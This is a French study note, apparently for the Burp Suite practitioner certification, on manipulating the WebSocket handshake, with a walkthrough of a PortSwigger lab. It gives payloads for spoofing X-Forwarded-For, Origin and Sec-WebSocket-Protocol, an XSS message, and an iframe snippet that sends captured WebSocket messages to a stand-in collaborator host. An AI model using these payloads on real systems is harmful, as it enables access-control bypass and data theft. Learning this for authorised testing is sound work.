---
tags: [bscp, client-side, websockets]
niveau: practitioner
statut: en cours
---
# WebSocket - Altération du handshake

## En bref
- Le handshake WebSocket est une requête HTTP classique avec `Upgrade: websocket`. Tout ce qu'il contient (cookies, headers custom, IP source) est une surface d'attaque avant même que la connexion ne s'ouvre.
- Les failles typiques viennent de la confiance aveugle dans des headers client comme `X-Forwarded-For`, ou d'un filtre XSS qui s'applique seulement sur le path mais pas sur le contenu des messages qui suivent.
- La session applicative est généralement fixée au moment du handshake, pas renégociée par message.

## Principe
- Le serveur voit un `GET /chat HTTP/1.1` + `Upgrade: websocket` avec les headers que le client (ou l'attaquant) a choisi d'envoyer.
- Si l'application décide quoi que ce soit sur la base d'un header modifiable (IP, langue, flag), il suffit de forger le handshake pour contourner.
- Après le `101 Switching Protocols`, la session est verrouillée : les décisions d'auth et de filtrage prises au handshake courent sur toute la connexion.

## Trois raisons de manipuler le handshake
1. Élargir la surface : changer une valeur de header pour entrer dans un flux privilégié (bypass d'IP allowlist, de rate-limit, de blacklist via `X-Forwarded-For`).
2. Rouvrir une connexion : une attaque qui casse la WS (payload mal formé, flood) oblige à refaire un handshake, souvent avec les mêmes conditions.
3. Rafraîchir un token : un jeton signé dans la query string du handshake peut expirer, il faut en obtenir un neuf puis reconnecter.

## Manipuler le handshake dans Burp
1. Envoyer un message WebSocket existant au Repeater (clic droit > Send to Repeater).
2. Dans l'onglet Repeater WS, cliquer l'icône crayon à côté de l'URL. Trois options : réutiliser la connexion ouverte, cloner la connexion, ou reconnecter.
3. Pour cloner ou reconnecter, Burp affiche la requête de handshake complète : modifier les headers avant Connect.
4. Cliquer Connect. Si le serveur répond `101 Switching Protocols`, la nouvelle connexion est utilisable dans le même onglet pour envoyer des messages.

## Variantes et exploits

Placeholders : `<LAB>` = `<lab-id>.web-security-academy.net`, `<IP>` = IP forgée (non-blacklist), `<ORIGIN>` = origine attaquante.

### WS-H1 - Bypass IP allowlist via X-Forwarded-For
Lab PortSwigger "Manipulating the WebSocket handshake". Le serveur consulte `X-Forwarded-For` pour décider d'accepter la connexion. Ajouter le header au handshake dans Repeater avant Connect.

| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| `X-Forwarded-For: <IP>` dans le handshake | reverse proxy ou app qui fait confiance au header | `101 Switching Protocols` au lieu de `401 blacklisted` | si l'infra valide la chaîne XFF ou utilise `True-Client-IP` à la place |

```http
// WS-H1 handshake avec X-Forwarded-For forgé
GET /chat HTTP/1.1
Host: <LAB>
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w==
Connection: keep-alive, Upgrade
Cookie: session=<SESSION>
Upgrade: websocket
X-Forwarded-For: 1.1.1.1
```

### WS-H2 - Validation Origin faible
Le serveur devrait rejeter un `Origin` non autorisé mais accepte parfois `null`, un wildcard, ou n'en fait rien. Tester systématiquement.

| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| `Origin: null` (iframe sandboxed) | regex trop lax | handshake 101 depuis origine arbitraire | validation stricte avec allowlist exacte |
| `Origin: https://evil.<LAB>` | validation par préfixe ou suffixe | handshake 101 | validation par egalité stricte |
| suppression du header Origin | serveur ne tolère pas l'absence | 101 inattendu | serveur qui bloque l'absence |

```http
// WS-H2 origin null depuis iframe sandboxed
Origin: null
```

```html
<!-- WS-H2 pour générer Origin=null -->
<iframe sandbox="allow-scripts" srcdoc='<script>
  var ws = new WebSocket("wss://<LAB>/chat");
  ws.onmessage = e => fetch("https://<COLLAB>", {method:"POST",body:e.data});
</script>'></iframe>
```

### WS-H3 - Reconnexion avec handshake forgé dans Repeater
Utile quand le handshake normal a passé un check qui ne se refait pas, ou quand un token embarqué a expiré. Dans Burp WebSocket Repeater, icône crayon > Reconnect.

| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| handshake cloné, headers modifiés avant Connect | besoin d'une nouvelle session WS dans le même contexte | onglet Repeater WS opérationnel avec la nouvelle connexion | si le serveur lie la connexion à l'état d'un cookie horodaté, cookie à rafraîchir aussi |

```http
// WS-H3 handshake reconnect avec token frais
GET /chat?token=<TOKEN_FRAIS> HTTP/1.1
Host: <LAB>
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w==
Connection: keep-alive, Upgrade
Cookie: session=<SESSION>
Upgrade: websocket
```

### WS-H4 - Détournement via Sec-WebSocket-Protocol
Certaines applis utilisent `Sec-WebSocket-Protocol` comme canal pour un sous-protocole ou un flag d'autorisation. Si la valeur est consommée comme un paramètre de session, elle peut être forgée.

| Payload | Contexte | Signal attendu | Limites |
| --- | --- | --- | --- |
| `Sec-WebSocket-Protocol: admin` | app lit le header pour un flag de rôle | connexion ouverte avec le rôle admin | header ignoré ou validé contre une liste blanche |

```http
// WS-H4 sous-protocole forgé
Sec-WebSocket-Protocol: admin
```

## Pièges BSCP
- Les filtres XSS côté WebSocket sont souvent appliqués au contenu du message, pas au handshake. Bypasser par le handshake (ex : `X-Forwarded-For: 1.1.1.1` pour passer une IP blacklist) débloque l'accès, pas la XSS elle-même.
- `Sec-WebSocket-Key` est aléatoire mais n'est **pas** une protection CSRF. Il sert uniquement à éviter les faux positifs de proxys cache. Ne pas confondre avec un jeton anti-CSRF.
- Une fois la WS reconnectée via Repeater, vérifier que le cookie de session est toujours cohérent. Un handshake modifié mais avec le cookie d'origine peut piéger la session dans un état hybride.

## Journal des labs
### Lab: Manipulating the WebSocket handshake to exploit vulnerabilities
This online shop has a live chat feature implemented using WebSockets.
It has an aggressive but flawed XSS filter.
To solve the lab, use a WebSocket message to trigger an `alert()` popup in the support agent's browser.
#### Solution
1. Dans Burp browser, visiter `/chat`. Une 401 "This address is blacklisted" s'affiche : c'est le point à bypass.
2. Dans Proxy > HTTP history, trouver le GET `/chat` qui a renvoyé 401. Clic droit > Send to Repeater.
3. Dans Repeater, ajouter le header :
   `X-Forwarded-For: 1.1.1.1`
   Envoyer. Réponse 200 avec le HTML du chat et un form qui pointe vers `wss://<lab>/chat`.
4. Sur la même requête (avec `X-Forwarded-For: 1.1.1.1`), clic droit > Send to Repeater as WebSocket (ou "Upgrade to WebSocket" selon la version).
5. Dans l'onglet WebSocket, le handshake embarque déjà `X-Forwarded-For: 1.1.1.1`. Connect. Réponse `101 Switching Protocols`.
6. Dans la zone Message du Repeater WS, envoyer :
   ```html
   <img src=1 onerror='alert(1)'>
   ```
7. Le lab bascule en Solved dès que le bot support agent reçoit le message.

## Voir aussi
- [[WebSockets]] (overview)
- [[WebSockets-altering-messages]]
- [[WebSockets-CSWSH]]
- [[Payloads-cheatsheet]] : références `WS-H*`.
